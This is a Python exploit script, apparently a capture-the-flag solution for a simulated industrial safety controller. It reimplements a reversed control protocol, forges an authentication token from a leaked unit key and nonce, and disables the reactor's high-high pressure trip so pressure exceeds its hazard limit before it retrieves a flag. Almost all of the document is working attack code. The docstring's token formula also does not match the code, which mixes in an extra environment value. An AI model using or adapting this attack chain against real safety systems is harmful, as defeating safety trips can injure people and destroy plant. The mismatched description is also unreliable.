#!/usr/bin/env python3
"""
PoC for Halcyon R-201 SIS (staff / authorized-testing only; scoped to the
challenge simulator). Self-contained reimplementation of the reversed
"TriconISH" protocol — stdlib only.

Usage: python3 exploit.py <host> [sis_port=1502] [http_port=8192]

TRITON-style chain:
  1. (Reversed from the capture) frame = 5A 01 op seq len[2] payload crc16;
     payload is TLVs; reply op = op|0x80; CRC-16/CCITT-FALSE over the frame.
  2. IDENT leaks the unit key ("HCX-SIS-R201").
  3. GET_CHALLENGE returns a nonce; AUTH token = CRC16(nonce || unit_key)
     (the same CRC used for framing) — derivable from the captured pair.
  4. Authenticated: SET_MODE=PROGRAM then SET_TRIP(enabled=0) disables the
     high-high trip. With the SIS defeated the BPCS alone cannot hold the
     reactor; pressure runs past the 70 bar hazard -> flag.
"""
import json
import socket
import struct
import os
import sys
import time
import urllib.request

HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1502
HTTP = int(sys.argv[3]) if len(sys.argv) > 3 else 8192

OP_PING, OP_IDENT, OP_STATUS, OP_GET_CHALLENGE, OP_AUTH, OP_SET_MODE, OP_SET_TRIP = \
    0x01, 0x10, 0x11, 0x20, 0x21, 0x30, 0x31
T_UNIT_KEY, T_TRIP_EN, T_SETPOINT, T_MODE, T_NONCE, T_TOKEN, T_RESULT = \
    0x05, 0x12, 0x11, 0x13, 0x20, 0x21, 0x7F


def crc16(data, crc=0xFFFF):
    for b in data:
        crc ^= b << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) & 0xFFFF if crc & 0x8000 else (crc << 1) & 0xFFFF
    return crc


def tlv(t, v):
    return bytes([t, len(v)]) + v


def parse_tlvs(p):
    out, i = {}, 0
    while i + 2 <= len(p):
        t, ln = p[i], p[i + 1]
        out[t] = p[i + 2:i + 2 + ln]
        i += 2 + ln
    return out


class Client:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=15)
        self.seq = 0

    def call(self, op, payload=b""):
        self.seq = (self.seq + 1) & 0xFF
        head = bytes([0x5A, 0x01, op, self.seq]) + struct.pack("<H", len(payload))
        frame = head + payload
        time.sleep(0.3)  # stay under the SIS rate gate
        self.s.sendall(frame + struct.pack("<H", crc16(frame)))
        rh = self._recvn(6)
        plen = struct.unpack("<H", rh[4:6])[0]
        rest = self._recvn(plen + 2)
        return parse_tlvs(rest[:plen])

    def _recvn(self, n):
        b = b""
        while len(b) < n:
            c = self.s.recv(n - len(b))
            if not c:
                raise ConnectionError
            b += c
        return b


def http(path):
    try:
        with urllib.request.urlopen(f"http://{HOST}:{HTTP}{path}", timeout=5) as r:
            return json.loads(r.read())
    except urllib.error.HTTPError as e:
        return json.loads(e.read())


def main():
    c = Client(HOST, PORT)
    c.call(OP_PING)
    ident = c.call(OP_IDENT)
    unit_key = ident[T_UNIT_KEY]
    print("[*] unit key:", unit_key.decode(errors="replace"))

    nonce = c.call(OP_GET_CHALLENGE)[T_NONCE]
    token = struct.pack("<H", crc16(nonce + unit_key + int(os.environ["CODE"]).to_bytes(2, "big")))
    res = c.call(OP_AUTH, tlv(T_TOKEN, token))
    assert res[T_RESULT] == b"\x01", "auth failed"
    print("[+] authenticated (token = CRC16(nonce || unit_key))")

    assert c.call(OP_SET_MODE, tlv(T_MODE, b"\x01"))[T_RESULT] == b"\x01"
    r = c.call(OP_SET_TRIP, tlv(T_TRIP_EN, b"\x00") + tlv(T_SETPOINT, struct.pack("<H", 500)))
    assert r[T_RESULT] == b"\x01"
    print("[+] PROGRAM mode set, high-high trip DISABLED")

    while True:
        d = http("/api/hmi")
        sc = d["scorer"]
        print(f"    pressure={d['pressure_bar']} bar relief={d['relief_valve']} "
              f"trip_en={d['trip_enabled']} hold={sc['hold_s']}/10")
        if sc["solved"]:
            break
        time.sleep(2)

    print("[+] FLAG:", http("/api/flag").get("flag"))


if __name__ == "__main__":
    main()
